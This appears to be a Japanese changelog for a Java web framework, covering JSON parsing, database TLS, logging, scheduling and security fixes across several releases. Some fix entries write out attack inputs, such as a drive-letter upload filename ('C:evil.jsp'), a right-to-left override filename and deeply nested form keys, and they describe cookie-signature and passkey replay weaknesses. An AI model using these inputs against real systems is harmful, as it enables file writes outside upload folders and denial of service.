| **`LocalDate` や `UUID` を JSON にすると、JSON が壊れていました**（D-307） | `LocalDate` / `LocalTime` / `Instant` / `OffsetDateTime` / `ZonedDateTime` / `Duration` / `java.sql.Date` / `java.sql.Time` / `Calendar` / `UUID` / `Optional` などを書くと、`Dson.encodes` は空文字、`getJsonString` は `{}`（同じ Data のほかの値も消える）、`outputJsonString` は途中で切れた JSON になっていました。それぞれ決まった形で書きます（日時は `Date` と同じくサーバーの時間帯にそろえます）。形は [ユーティリティ](https://jimble.io/ja/util) の「書き出し」にあります |
| **JDK のクラスを、中のフィールドを読みに行って壊していました**（D-307） | 書き方の決まっていない JDK のクラス（`Locale` / `Currency` / `InetAddress` など）は、`toString()` の文字列で書きます |
| **`Convertor` の型変換の取りこぼしを直しました**（D-307） | 自分を含む Map を `Data` にすると `StackOverflowError` になっていたのを、そこを `null` にして止めます。record の `List<LineItem>` の要素が Map のままだったのを `LineItem` にします（要素が `Map.of` だと `NullPointerException` でした）。`LocalDate` / `LocalDateTime` / `UUID` にも変換できます。文字 → `byte[]` は UTF-8 の byte 列にします（これまでは `[0]`）。`byte[]` の JSON → `Data` に、各 byte が `"0"`..`"n"` のキーで混ざっていたのを直しました |
| **知らないキーの名前を、上限なしに覚えていました**（D-307・D-226 の残り） | リクエストのキーを Bean に写すたびに、知らないキーの名前を覚えていて、キーを変えて送り続けるとメモリが増えました。覚えません。`transient` の項目にも書きません |

### 足したこと

| | |
|---|---|
| **型変換のモジュール `jimble-converter`**（D-307） | jimble のほかのモジュールにも外のライブラリにも依存しない型変換です。`Converter.convert(map, Order.class)` / `Converter.convert(rows, new TypeRef<List<Item>>() {})` で、Map・Bean・record・コレクション・配列・日時のあいだを変換します。意味がはっきりしているゆるさ（全角の数字・`"1,234"`・`yes` → true など）は受け付け、値が変わってしまうもの（`1.5` → int・桁あふれ・ありえない日付）は、場所（`$.items[1].qty`）を付けた `ConversionException` にします。`ConverterOptions.LENIENT` で、読めない値を null / 0 にもできます。危ない型（`Class`・`InetAddress`・`Pattern`・`File`）は、許さなければ作りません。`Convertor` / `Data` の型変換も、これで変換します（古い設定キー・`addConvertor` で足した変換器・XML の `Document` のときだけ、これまでの変換器を使います） |
| **`jimble-converter` に、型ごとの変換のしかたを足せるようにしました**（D-307） | `ConverterOptions.builder().typeConverter(Money.class, value -> Money.parse(value.toString()))` で足します。決まった変換より先に使い、入れ子の項目にも効きます。危ない型（`Pattern` など）も、足せば作れます |
| **`jimble-json` で JSON を型に読めるようにしました**（D-307） | `Json.read(json, Order.class)` / `Json.read(json, new TypeRef<List<Item>>() {})` で、Bean・record・List・Map・配列・Optional に読みます。木を作らずに読みながら入れます。`JsonReadOptions.snakeCaseKeys(true)` で `user_name` を `userName` に入れます |
| **`jimble-json` で JSON を書けるようにしました**（D-307） | `Json.write(value)` / `Json.write(value, options)` で書きます。`JsonWriteOptions` で、時差を残す（`keepOffset`。`2026-10-24T19:00:00+09:00` の形）、循環参照のとき例外にする・空にする・`null` にする（`JsonCycle`。`Json.write` の既定は例外）、型ごとの書き方を足す（`typeWriter`）などを決められます。`Dson` / `Data` の書き出しも、これで書きます（形はこれまでと同じです） |

### 速くしたこと

| | |
|---|---|
| **JSON を Bean / record に読むのが 3〜9 倍速くなりました**（D-307） | `Data` の木を作ってから型変換で写していたのを、読みながら入れるようにしました（record は 9 倍ほど、Bean は 3 倍ほど） |
| **`Convertor` / `Data` の型変換が速くなりました**（D-307） | `Data` → record は 18 倍ほど、`Data` → Bean と `List<Data>` → `List<Bean>` は 3〜4 倍、日時の文字 → `Date` は 30 倍ほど速くなりました。日時の形を 31 通り順に試していたのをやめ、型ごとの写し方を1回だけ調べて覚えます。割り当ても 2〜15 分の 1 です |
| **JSON を書くのが 1〜2 割速くなりました**（D-307） | `OutputStream` に UTF-8 で書くときは、JDK の Writer を通さずにバイトにします。割り当ても、`OutputStream` へは半分ほどになりました |

---

## 2.6.0（2026-10-24）

**JSON を読む部品を作り直した版です。すべての人に上げてほしい版です**（[GHSA-5mqv-2g7c-fp23](https://github.com/hidemikimura/jimble/security/advisories/GHSA-5mqv-2g7c-fp23)）。
JSON の読み手を新しいモジュール `jimble-json` にし、読むのが 2〜4 倍速くなりました。MySQL / MariaDB のドライバを 4.0 にしました。
上げる前に見るところは4つです。**MySQL を使っているなら、接続の URL に `sslMode` を書く必要があるかを先に確かめてください**（何も書いていなければ、起動時に繋がらずに落ちることがあります）。壊れた JSON は例外になり、JSON の数値などに上限が付きます。

### 上げる前に見るところ

| | |
|---|---|
| **MySQL / MariaDB への接続が、既定で TLS を使い、サーバーの証明書を確かめるようになります** | `jimble-db` が持つドライバ（MariaDB Connector/J）を 4.0 にしたためです（`sslMode` の既定が `verify-full` になりました）。これまでは、何も書かなければ暗号化せずに繋いでいました。**証明書を確かめられないと、起動時に繋がらずに落ちます**（自己署名の証明書の MySQL では `Cannot use authentication plugin caching_sha2_password with a Self signed certificates`）。本番は `sslMode=verify-full&serverSslCert=...` でサーバーの CA 証明書を渡し、手元の DB は `sslMode=disable` を書いてください。書き方は [DB](https://jimble.io/ja/db) の「接続の暗号化（TLS）」にあります。MariaDB 11.4 以降のサーバーは、何も書かずに繋がります |
| **`select` に結果の無い文（`UPDATE` など）を渡すと、例外になります** | ドライバ 4.0 の `executeQuery()` が、JDBC の決まりどおり結果を返さない文を断るようになったためです。これまでは空の結果が返っていました。更新は `update` / `execute` で書いてください |
| **壊れた JSON を、黙って通さずに例外にします**（D-307） | JSON を読む部品を作り直し、新しいモジュール `jimble-json` にしました（`Dson` / `Data.fromJsonString` / リクエストの本文 / DB の JSON 列はこれで読みます）。区切りの抜け（`{"a":1 "b":2}` / `[1,,2]`）、値の無いキー（`{"a":}`）、壊れたエスケープ（`\q` / `\u12`）、一番外がオブジェクトでも配列でもないものは `JsonParseException` になります。Reader / InputStream から読んだときも、閉じていない JSON や後ろの余分なものを断ります（これまでは途中までの値を返していました）。クォートの無いキー・シングルクォート・末尾のカンマ・コメントは、これまでどおり読めます。クォートの無い `NaN` / `Infinity` は、文字列ではなく Double になります |
| **JSON の数値は 1000 文字まで、入れ子は 512 段まで、文字列は 2000 万文字までです**（D-307） | 超えると `JsonParseException` です |

### 直したこと

| | |
|---|---|
| **JSON の数値の読み方を直しました**（D-307） | [GHSA-5mqv-2g7c-fp23](https://github.com/hidemikimura/jimble/security/advisories/GHSA-5mqv-2g7c-fp23) を見てください |
| **MQ のやり直しが、`retry_backoff` より最大 1 秒早く走っていました** | DB に渡す時刻はミリ秒が切り捨てられるため、次にやる時刻（`scheduled_at`）が秒に切り捨てて書かれ、取り出しで比べるいまの時刻も切り捨てていました。合わせると、待ちが「`retry_backoff` − 1 秒」から `retry_backoff` までのどこかになっていました（`retry_backoff = 1s` では、ほとんど待たずにやり直すこともありました）。次にやる時刻を秒に切り上げて書くので、`retry_backoff` より短くはなりません（最大 1 秒長くなります） |

### 足したこと

| | |
|---|---|
| **JSON のモジュール `jimble-json`**（D-307） | jimble のほかのモジュールにも外のライブラリにも依存しない、JSON の読み手です。`Json.read(...)` で Map / List の木を読みます。例外（`JsonException`）に、どこがおかしいか（行と文字の位置）が載ります。`jimble-util` が依存するので、アプリが書き足す必要はありません |

### 速くしたこと

| | |
|---|---|
| **JSON を読むのが 2〜4 倍速くなりました**（D-307） | 読む前に全文をもう1回なめていたこと、文字を1つずつ足していたこと、数値ごとに BigDecimal を作っていたことをやめました。`List` を指定して読むと木をもう一度作り直していたのも、やめました。割り当ても 2〜5 分の 1 です |

### 依存

| | |
|---|---|
| **MariaDB Connector/J 3.5.10 → 4.0.0** | jimble-db が実行時に使います。3.5.11 の直し（`DatabaseMetaData#getURL()` にパスワードが出ていた、サーバーが送る長さを確かめずに読んでいた、など）も入っています。仮想スレッドでドライバのロックがキャリアを押さえなくなりました。Java 17 以上が要ります（jimble は 25） |

---

## 2.5.12（2026-10-22）

**アクセスログにクエリの秘密が出ていた人向けの版です。**`?token=...` などの値を `***` にして出します。
上げる前に見るところは1つです。アクセスログの `query` で、`token` などの値が `***` になります。

### 上げる前に見るところ

| | |
|---|---|
| **アクセスログの `query` で、`token` などの値が `***` になります**（D-306） | `/reset?token=abc&page=2` は `token=***&page=2` と出ます。アクセスログのクエリの値で集計・検索しているなら、伏せる名前に当たっていないかを確かめてください。伏せる名前は [ログ](https://jimble.io/ja/log) にあります |

### 直したこと

| | |
|---|---|
| **アクセスログに、クエリの `token` や `password` がそのまま出ていました**（D-306） | パスワード再設定のリンクの `?token=...`、署名つき URL の `?signature=...`、`?api_key=...` などが、そのままログに残っていました。キーを残して値だけ伏せます。名前は `%74oken` のようなエンコードを戻してから比べます。アプリ固有の名前は `server.access_log_mask` で足せます。**パスに入れたトークン（`/reset/{token}`）は伏せられません**（秘密はパスに入れないでください） |
| **伏せる名前の一覧が、場所によって違っていました**（D-306） | HTTP クライアントのログと、検査に落ちたとき（422）に返す入力値で別々に持っていて、片方にしか無い名前（`api_key`・`signature`・`pin`・`otp` など）がありました。アクセスログも含め、同じ一覧を使います。422 で返す入力値から落とす名前も増えています |

---

## 2.5.11（2026-10-21）

**マルチテナントの SaaS で API のトークンを使っている人向けの版です。**トークンの `lookup` でリクエスト（Host）を見て、テナントを照合できるようになりました。`router.ignore_case` と `router.redirect_to_canonical` を両方有効にしている人は、`path()` の中のルートの寄せ先が直ります。
上げる前に見るところはありません。

### 足したこと

| | |
|---|---|
| **API のトークンの `lookup` に、リクエストも渡せるようにしました**（`ApiToken.authenticate((context, realm, id) -> ...)`・`PrincipalLookup`。D-305） | マルチテナントの SaaS で、トークンの利用者のテナントとリクエストのテナント（Host）を `lookup` の中で照合できます。テナントが違えば `null` を返すと、止めた利用者と同じ 401 になります（テナントが違うことは応答で分かりません）。`lookup` の中で `session()` を呼ぶと、分かりやすい例外になります（トークンのリクエストにセッションの Cookie を出さないため）。ID だけ・種別と ID だけを受け取る形も、そのまま使えます |

### 直したこと

| | |
|---|---|
| **`router.ignore_case` と `router.redirect_to_canonical` を両方有効にすると、`path()` の中のルートで寄せ先（Location）が壊れていました**（D-304） | 寄せ先の綴りを、`path()` の中の相対のパターンで作っていたためです。`path("/admin", ...)` の中の `/users/{id}` に `/ADMIN/USERS/1` が当たると、`/users/USERS/1` に 301 で寄せていました。絶対パスのパターン（`/admin/users/{id}`）で寄せます。ルートの絶対パスのパターンは `Route.fullPattern()` で読めます |

---

## 2.5.10（2026-10-20）

**API のトークンを、管理画面と顧客の両方で使えるようにした版です。**管理者と顧客で利用者の表が別でも、トークンの利用者を種別ごとに引き分けられます。これまでの書き方はそのまま動きます。
上げる前に見るところはありません。

### 足したこと

| | |
|---|---|
| **API のトークンの利用者を、ログインの種別ごとに引けるようにしました**（`ApiToken.authenticate((realm, id) -> ...)`。D-303） | トークンは種別（`Auth.REALM`）ごとに持っていましたが、`lookup` が ID しか受け取らないので、管理者と顧客で利用者の表が別だと、ID 1 のトークンがどちらの ID 1 かを引き分けられませんでした。種別も受け取る形を足しました。ID だけを受け取る形もそのまま使えます |

### 依存

| | |
|---|---|
| **Caffeine 3.3.0 → 3.3.1** | jimble-util が使います（メモリのキャッシュ） |

---

## 2.5.9（2026-10-17）

**2.5.8 に上げた人、特に jooby_base から移した DB を使っている人は上げてください。**jooby_base から移した DB では、2.5.8 で足すはずの列が足されず、cron のバッチがどれも走らなくなっていました。2.5.9 の起動時に、足りない列が足されます（手で足す必要はありません）。
上げる前に見るところはありません。

### 直したこと

| | |
|---|---|
| **jooby_base から移した DB で 2.5.8 に上げると、cron のバッチがどれも走らなくなっていました**（D-302） | 移した `batch_master` は表のコメントが「バッチマスタ:6」などで、jimble の版（2.5.8 で 3）より大きいため、2.5.8 で足す列（`last_fired_at`・`fire_count`）が飛ばされていました。起動は通りますが、cron の回ごとに「この回を走らせてよいか確かめられませんでした」とエラーログが出て、バッチは走りません。**2.5.9 に上げれば、起動時に足りない列が足されます**（手で足す必要はありません。表のコメントの版は下げません） |
| **同じ形で、ほかの表の列も足されないことがありました**（D-302） | MQ の表の `traceparent`（移植元は 4 回の ALTER で育った表です。足されていないと、積むときに失敗します）、`db_value` の `cache_second`・`description`、ログインの記憶の表の `realm` です。どれも 2.5.9 の起動時に、無ければ足されます |
| **表の版を当てている途中で止まると、次の起動から Duplicate column で起動しなくなっていました**（D-302） | 表のコメントの版を、全部の版を当てたあとで1回だけ書き換えていたためです。版を1つ当てるごとに書き換えます。列を足す版は、コメントの版ではなく列があるかで当てるかを決めるので、列だけ残って止まった表でも起動が通ります |
| **台ごとに登録しているバッチが違うと、cron の回がどの台でも走らないことがありました**（D-302） | 2.5.8 のスケジューラは、そのバッチが自分の台に登録されているかを見る前に、cron の回を取っていました。登録していない台が先に取ると、どの台でも走りませんでした |

---

## 2.5.8（2026-10-16）

**スケジューラを複数台で動かしている人向けの版です。**すぐ終わるバッチが、同じ cron の回に、同時実行数を超えて台数分走ることがありました。上げると、cron の1回で走るのは同時実行数まで（既定の 1 なら1台だけ）になります。
上げる前に見るところは2つです。`batch_master` に列 `last_fired_at` と `fire_count` が足されます（起動時に自動で足します）。同時実行数を 0（上限なし）にしたバッチは、これまでどおり台数分走ります。

### 上げる前に見るところ

| | |
|---|---|
| **`batch_master` に列 `last_fired_at` と `fire_count` が足されます**（D-300 / D-301） | `BatchTables.install` が起動時に足します（自分で ALTER する必要はありません）。cron の最後に走らせた回（エポック秒）と、その回で走らせた数を持ちます |
| **cron の1回で走るのは、何台で動かしても同時実行数までになります**（D-301） | 同時実行数（`allow_concurrent_execution`）が 1 なら1台、2 なら2台まで、0（上限なし）なら台数分です。すぐ終わるバッチでも、この数を超えません |

### 直したこと

| | |
|---|---|
| **スケジューラを複数台で動かすと、すぐ終わるバッチが同じ回に台数分走ることがありました**（D-300） | どの台にも同じ回の時刻が来て、止めていたのは「いま走っている数」だけでした。ほかの台より先に終わったバッチは、時刻が少し遅れて来た台（確かめる間隔は1秒、それに時計のずれ）でもう一度走っていました。`batch_master` の最後の回とその回で走らせた数を進められた台だけが、同時実行数まで走らせます |

### 依存

| | |
|---|---|
| **PostgreSQL JDBC ドライバ 42.7.13 → 42.7.14** | jimble-db が実行時に使います |
| **OpenTelemetry 1.66.0 → 1.67.0** | jimble-otel が使います |
| **commonmark 0.30.0 → 0.30.1** | jimble-docs が使います |
| **Gradle 9.8.0 → 9.8.1** | jimble 自身のビルドに使います（使う人のプロジェクトには関係しません） |

---

## 2.5.7（2026-10-10）

**API のトークンを使っている人向けの小さな直しの版です。**API のトークン（`ApiToken.authenticate`）で入るリクエストのたびに出ていた、セッションの保存し忘れの警告が出なくなります。動きは変わりません。

### 直したこと

| | |
|---|---|
| **API のトークンで入ったリクエストのたびに、「セッションを変更しましたが save() が呼ばれていません」と警告が出ていました**（D-299） | `ApiToken.authenticate` は、そのリクエストのあいだだけのログインをセッションに書きますが（保存先は「なし」で、Cookie は出しません）、`save()` を呼んでいなかったためです。`Auth.NO_SESSION` のルート（MCP など）でも出ていました。動きは変わらず、警告だけが出なくなります |

---

## 2.5.6（2026-10-10）

**JSON の数値の読み方を直した版です。すべての人に上げてほしい版です**（GHSA-m5x4-mc8p-78gw）。
上げる前に見るところは1つです。JSON の小数は `Double` で返ります（これまでは `Float`）。

### 上げる前に見るところ

| | |
|---|---|
| **JSON の小数は `Double` で返ります**（D-298） | これまでは `Float` でした。`Data.fromJsonString` やリクエストの本文の JSON から `get("price")` で取った値を `Float` にキャストしているなら、`getDouble` / `getBigDecimal` で取ってください。`getFloat` / `getDouble` / `getBigDecimal` で取っているなら、そのままで動きます |

### 直したこと

| | |
|---|---|
| **JSON の数値の範囲の扱いを直しました**（D-298） | [GHSA-m5x4-mc8p-78gw](https://github.com/hidemikimura/jimble/security/advisories/GHSA-m5x4-mc8p-78gw) を見てください |
| **JSON の小数の桁が落ちていました**（D-298） | `Float` で返していたので、`1234567.89` が `1234567.9` になり、`0.1` を `getDouble` で読むと `0.10000000149011612` になっていました。`.` の無い指数の小数（`1e-3`）は、整数として切り捨てて `0` になっていました |

---

## 2.5.5（2026-10-09）

**MQ と SQL 結果キャッシュを速くした版です。**MQ でワーカーを増やしても処理件数が伸びなかった人、SQL 結果キャッシュを Redis かメモリに置いている人は上げてください。
上げる前に見るところは2つです。`mq.poll_min` は「キューが空のときの最初の待ち」の意味だけになります（全員が処理中のときは、ワーカーの手が空くまで待ちます）。SQL 結果キャッシュを Redis に置いているなら、上げたあと、プロセスごとに最初に全部消すときだけ、前の版が入れたキーを消すためにこれまでどおり走査します。

### 直したこと

| | |
|---|---|
| **JSON の配列の列を含む結果が、SQL 結果キャッシュから読み戻せませんでした**（D-297） | 読み戻すときに通すクラスに、JSON の配列の列の型（`JsonArrayList`）が入っていませんでした。ヒットするたびにエラーのログを出して DB を引き直していました（キャッシュが効いていませんでした） |
| **`Table` の列の一覧を、詰め終わる前に別のスレッドへ渡しうるところがありました**（D-296） | 「取得済み」の印を `volatile` にしました |

### 足したこと

| | |
|---|---|
| **MQ の処理件数を測るスクリプト**（`jimble-load/mq-load.sh`） | 何もしない処理（か、決まった時間だけ眠る処理）を積んで、MySQL・PostgreSQL それぞれでスレッド数ごとの件数/秒を出します。公開する部品には入りません |

### 性能

| | |
|---|---|
| **MQ の取り出し役が、手の空いたワーカーの数だけまとめて取るようになりました**（D-295） | これまでは1回の取り出しで1件だけ取っていたので、1件ごとに DB と5回やり取りし、ワーカーを何本に増やしても秒あたりの件数が増えませんでした（手元の Mac で MySQL 約 550 件/秒・PostgreSQL 約 1,200 件/秒で頭打ち）。いまはワーカーを増やすぶんだけ伸びます（32 本で MySQL 約 5,000 件/秒・PostgreSQL 約 8,800 件/秒）。取るのは待っているワーカーの数までなので、先読みはしません（止めても `running` の行は残りません） |
| **全員が処理中のとき、取り出し役がワーカーの手が空くのを待つようになりました**（D-295） | これまでは `mq.poll_min`（10ms）だけ眠っていたので、数 ms で終わる処理を少ないスレッドで回すと、ワーカーが待たされていました（2本・5ms の処理で約 130 件/秒 → 約 240 件/秒）。`mq.poll_min` は「キューが空のときの待ちの最初」の意味だけになります |
| **SQL 結果キャッシュの置き場が Redis のとき、全部消すたびに Redis の全部のキーを走査していました**（D-296） | 生 SQL の更新（`db.execute("UPDATE ...")`）のたびに `deleteByPattern` で走査していました（セッションなど、ほかのキーも含めて）。入れたキーとタグの集合の名前を覚えておき、それだけを消します |
| **SQL 結果キャッシュの置き場がメモリのとき、ヒットのたびに全部の行を読み戻していました**（D-296） | Redis・DB と同じく Java の直列化で書き出して持っていました。行のまま持ち、渡すときに複製します（100 行 × 10 列のヒット 1 回が 約 130µs → 約 7µs）。複製の仕方を知らない型が入っていたときだけ、これまでどおり書き出して持ちます |
| **入れ子の `IN`・`NOT IN`・`EXISTS` の副問い合わせで、パラメータを何度も組み立てていました**（D-296） | 入れ子になるたびに倍になっていました。1回だけにしました |
| **呼ぶたびに正規表現を作っていたところを、作り置きにしました**（D-296） | `whereList(Data)` のキーの分け方、`in`・`between` を文字列で渡したときの分け方、SQL 結果キャッシュのタグの数値の見分け |

---

## 2.5.4（2026-10-06）

**codegen の生成物の直しと、依存の更新の版です。**テーブルや列の多い DB で codegen を使っているなら上げてください（生成したスキーマのクラスのコンパイルで、javac のスタックを使い切りそうになっていました）。
上げたあとで codegen を流し直すと、スキーマのクラスの形が変わります（`SchemaSQL` の中身は同じ）。`codegenCheck` を CI で使っているなら、生成物をコミットし直してください。

### 足したこと

| | |
|---|---|
| **バッチの完了・失敗のログに、かかった時間を出す** | `バッチが終わりました(1234 ms): ...` / `バッチが失敗しました(1234 ms): ...` のように、始めてからのミリ秒を出します |

### 直したこと

| | |
|---|---|
| **codegen が作るスキーマのクラスの `SchemaSQL` が、javac のスタックを使い切りそうになっていました**（D-294） | 全テーブルぶんを「+」でつないだ1つの式（大きな DB では約 1,400 行・数千の「+」）にしていたので、javac が入れ子をたどる再帰が深くなり、スタックの限界すれすれでした。テーブルごとの private メソッドで、1行ずつ `StringBuilder` に足して組み立てます。`SchemaSQL` の中身は同じです。**codegen を流し直すと、スキーマのクラスの形が変わります** |

### 依存

| | |
|---|---|
| **logback 1.6.4 → 1.6.5** | 脆弱性の修正（CVE-2026-104721。`SiftingAppender` で MDC の値をファイル名に使うところ）を含みます。jimble は MDC を使っていません |
| **Redisson 4.7.0 → 4.8.0** | 機能の追加が中心です |
| **Tika 4.0.0 → 4.1.0** | jimble が使う種類の判定（tika-core）に変わりはありません |

---

## 2.5.3（2026-10-05）

**プロキシの後ろでの HTTPS の判定と、設定ファイルの選び方を足した版です。**これまでの振る舞いは変わりません（`server.trust_proxy = true` にしているときだけ、`scheme()` が `X-Forwarded-Proto` を見るようになります）。
TLS をロードバランサで終端していて `security_headers.hsts` を書いているなら、上げると HSTS のヘッダが出るようになります。

### 足したこと

| | |
|---|---|
| **`-Djimble.conf` で、環境は変えずに読む設定ファイルだけ替える**（D-293） | `-Djimble.conf=application.batch` なら、環境（`env`）に関係なくクラスパスの `application.batch.conf` だけを読みます。環境はそのまま（`local` なら `isLocal()` も true）なので、同じアプリをバッチとして動かすときなどに使えます。見つからなければ起動時に落とします |
| **HTTPS の判定に `X-Forwarded-Proto` を使う**（D-292） | `server.trust_proxy = true` なら、`request().scheme()` と新しい `request().isSecure()` が、前段のプロキシが付けた `X-Forwarded-Proto` を見ます。TLS をロードバランサで終端していても、https で来たことが分かります。`server.trusted_proxies` を書いていれば接続元がそこにいるときだけ見て、値が複数なら右端（いちばん近い中継が付けたもの）を使います |

### 直したこと

| | |
|---|---|
| **プロキシの後ろで、HSTS のヘッダが出ていませんでした** | `security_headers.hsts` を書いても、https で来たかを接続そのもので見ていたので、TLS を前段で終端する構成では一度も出ていませんでした。`trust_proxy` なら `X-Forwarded-Proto` を見ます。jimble の `ReverseProxy` が転送先へ渡す `X-Forwarded-Proto` も、クライアントが使ったもの（前段から受けた値）になります |

---

## 2.5.2（2026-10-04）

**性能とセキュリティを見直した版です。**OIDC の `callback` を2引数・3引数で使っている（2.2.3 から起動時に例外）、レート制限でログインを守っている、remember-me で種別を使っている、パスキーを cookie のセッションで使っている、のどれかに当たるなら、すぐに上げてください。
上げる前に「上げる前に見るところ」の3つを確かめてください（2.2.2 以前の Cookie の署名・静的ファイルの置き場・`sql_cache.ttl` の単位）。`jimble new` で作ったアプリは、アクセスログを `AsyncAppender` で書くよう `conf/logback.xml` を書き換えると速くなります（[ログ](https://jimble.io/ja/log)）。

### 上げる前に見るところ

| | |
|---|---|
| **2.2.2 までの Cookie の署名を、既定で読まなくなりました**（D-291） | 2.2.2 までの署名は Cookie の名前に結びつかないので、取られた署名（フラッシュに入れさせた値など）を別の名前の Cookie に移し替えて使えました。`cookie.accept_legacy_signature` の既定を false にしました。**2.2.2 以前から上げるときは、移す間だけ `true` にしてください**（`sid` と `csrf_token` は読んだときに書き直されます）。非推奨の `Cookies.sign(値)` で作った署名も読まれなくなるので、`Cookies.sign(名前, 値)` に書き換えてください |
| **静的ファイルの置き場に空（`""` / `"/"`）を渡すと、起動時に落ちるようになりました**（D-277） | 空だとクラスパスの根から返していたので、`/static/application.conf`（鍵・DB のパスワード）や `.class` がそのまま取れました。`AssetHandler.mount("/static", "assets")` のように、専用のディレクトリを渡してください |
| **`sql_cache.ttl` に単位が無いと、起動時に落ちるようになりました**（D-267） | `ttl = 300` は `ttl = 5m`（または `300s`）に直してください。`0` は `0s` です。これまでも単位の無い値は読めず、**キャッシュに入れるたびに失敗してログに出るだけで、キャッシュが効いていませんでした**。`sql_cache.enabled = false` でも見ます |

### 直したこと

| | |
|---|---|
| **`Oidc.callback(プロバイダ, 関数)` と `Oidc.callback(プロバイダ, 関数, コードの画面)` が、ルートを登録したところで必ず例外になっていました**（2.2.3 から。D-269） | 二要素認証の種別を「ルートの `Auth.REALM`」にするため中で null を渡していましたが、渡した先の 4 引数の形が null を断っていました。ドキュメントどおりに書くとアプリが起動しませんでした。4 引数の形（種別を渡す）は前から動いています |
| **送信元ごとのレート制限が、宣言をまたいで同じ枠を分け合っていました**（D-270） | 数えるキーが IP（`RateLimit.of` なら渡した単位）だけだったため。ログインに `perIp(5, 1m)`、`/api` 全体に `perIp(60, 1m)` と書くと（ドキュメントの例のとおり）、**`/api` を叩くたびに枠が戻り、ログインの 5 回/分が効いていませんでした**（総当たりを止められない）。逆に、ログインで止められた人は `/api` 全体も止められました。キーに回数と時間を入れて、宣言ごとに数えます。上げた直後は数え直しになります |
| **remember-me で思い出した人を、Cookie の種別ではなくルートの種別でログインさせていました**（D-271） | 種別の無いルートで `Remember.restore("operator", ...)` が走ると（アプリ全体の `before` に置いたときなど）、**運用者 #7 が、種別なしの利用者 #7 として入れました**。締め出しの世代も、ルートの種別で引いていました。記憶の種別でログインさせます。ドキュメントの例（`/ops` に `Auth.REALM` を付けていなかった）も直しました |
| **フォームやクエリのキーの入れ子（`a.b.c` / `a[b][c]`）に深さの上限がありませんでした**（D-272） | `a.a.a....=1`（5 万段、100KB ほど）を送ると、入力チェックに落ちて 422 を返すところで `StackOverflowError` になりました（500 と大きなログ）。2.2.4 で JSON に入れた上限が、フォームとクエリには無かったためです。32 段を超えるキーは 400 にします |
| **入力チェックの 422 で、リストの中の秘密がそのまま返っていました**（D-272） | 2.2.3 で password / token などを落とすようにしましたが、`Data` の中だけを見ていて、`users[0][password]` や JSON の `{"users":[{"password":"..."}]}` は応答に載っていました。リストの中も見ます。64 段より深いところは写しません |
| **ログアウトした直後に、同じセッションの別のリクエストが保存すると、ログインが生き返っていました**（DB / Redis のセッション。D-275） | 保存が「無ければ作る」だったため、ログアウトの前に読み込んでいたリクエストが、消えたセッションを丸ごと書き戻していました。盗まれたセッション ID でログアウトしても、攻撃者が流し続けているリクエストでログインが戻りえました。読み込んだセッションは、まだあるときだけ書きます（Redis は確かめて書くのを1回で） |
| **アップロードのファイル名に、ドライブ指定（`C:evil.jsp`）と文字の向きを変える文字が通っていました**（D-276） | 古い IE のフルパス（`C:\...`）は外していましたが、`/` を含まない `C:evil.jsp` は `fileName()` にそのまま残り、Windows で `uploadDir.resolve(fileName())` とすると置き場所の外に書けました。`invoice\u202Efdp.exe` のように、一覧で `.pdf` に見える名前も通っていました。どちらも 400 にします（絵文字の組み合わせに使うゼロ幅接合子や、途中の `:` は通します） |
| **JVM と DB の時間帯が違うと、時刻を指定した MQ のメッセージとリトライが、時差のぶん遅れて拾われていました**（D-281） | `scheduled_at` は積むときに JVM の時刻で書くのに、取り出しでは DB の `NOW()` と比べていたためです（JST の JVM と UTC の DB なら 9 時間遅れる）。リトライの次の時刻は DB の `NOW()` に足して書いていて、こちらとも混ざっていました。書くのも比べるのも JVM の時刻にそろえました |
| **cookie のセッションでパスキーを使うと、取られたログインの要求を時間切れまで何度でも使えました**（D-290） | チャレンジはセッションから消して1度きりにしていましたが、cookie のセッションではチャレンジがブラウザの Cookie の中にあるので、ログインの前の Cookie を送り直せば戻ってきました（DB / Redis でも、同時に送られた2つはどちらも通りえました）。同期するパスキーは署名の回数が 0 のままなので、回数でも止まりません。プロキシや APM の記録・HAR に残った要求で、`auth.passkey.timeout`（既定 5 分）までログインし直せました。使ったチャレンジを `auth_passkey_challenge` に残し、2度目は断ります |
| **Redis のセッションを保存している最中に同じ人の別のリクエストが読むと、空のセッション（ログアウトした状態）が見えていました**（D-268） | 保存を「消す・キーの数だけ入れる・発行時刻を入れる・期限を付ける」の順に1つずつ Redis へ送っていたため。画面を並べて開いたときや、Ajax が重なったときに、たまにログイン画面へ飛ばされました。1つのトランザクション（MULTI / EXEC）でまとめて送ります。途中で落ちたときに期限の無いセッションが残ることも無くなりました。`session.store = "db"` / `"cookie"` は起きません |
| **`hash.password.pepper` を「ハッシュに混ぜる秘密」と書いていました**（ドキュメント） | 実際はハッシュの後ろに繋げて保存し、照合のときに外すだけで、DB が漏れたときの守りになりません（1.x から引き継いだ形）。[セッションとセキュリティ](https://jimble.io/ja/session-security) にそのとおり書き、守りが要るなら `hash.password.encrypt` と `cipher.key` を使うよう案内しました |
| **ドキュメントの設定例に、単位が無いものがありました** | `sql_cache.ttl = 300`（[キャッシュ](https://jimble.io/ja/cache)）、`cache.memory.expire = 0`、`server.max_request_size = 10485760` / `max_header_size = 16384`（[サーバー設定](https://jimble.io/ja/server)）。時間と大きさは単位を書く決まり（`5m` / `10MiB`）なので、例を直しました。`server.*` は起動時に、`cache.memory.expire` は入れるたびに例外になります |

### 性能

| | |
|---|---|
| **SQL 結果キャッシュを有効にすると、ほぼリクエストのたびにキャッシュが丸ごと消えていました**（D-273） | 生 SQL の更新は「どこに当たるか読めない」ので全部消しますが、jimble 自身も DB のセッション・MQ・レート制限・remember-me などを生 SQL で更新していたためです。Redis の置き場では、そのたびにキーを全部走査していました。jimble 自身の表だけを更新する文では消さないようにしました（設定で名前を変えたセッションの表と MQ のキューも含む）。アプリの表への生 SQL は、これまでどおり全部消します |
| **キャッシュを消すあいだ、DB のコネクションを持ったままでした**（D-273） | 置き場が `db` だと消すために2本目を取りにいくので、書くリクエストがプールの数だけ重なると、全員が2本目を待って止まりました（既定で 30 秒）。コネクションを返してから（トランザクションならコミットして返してから）消します |
| **`jimble new` の雛形が、アクセスログを同期で書いていました**（D-278） | 1リクエストに1行なので、それだけで秒あたりの本数が 3 割ほど落ちていました（D-172）。雛形の `conf/logback.xml` を、アクセスログだけ `AsyncAppender` で書く形にしました。**既定のままの `AsyncAppender` は混むと INFO を黙って捨てる**ので、捨てない設定（`discardingThreshold = 0`・`neverBlock = false`）にしてあります。止めるときは jimble が最後に logback を閉じて、溜まった行を書き出します。**前の版で作ったアプリは、`conf/logback.xml` を [ログ](https://jimble.io/ja/log) のとおりに書き換えてください** |
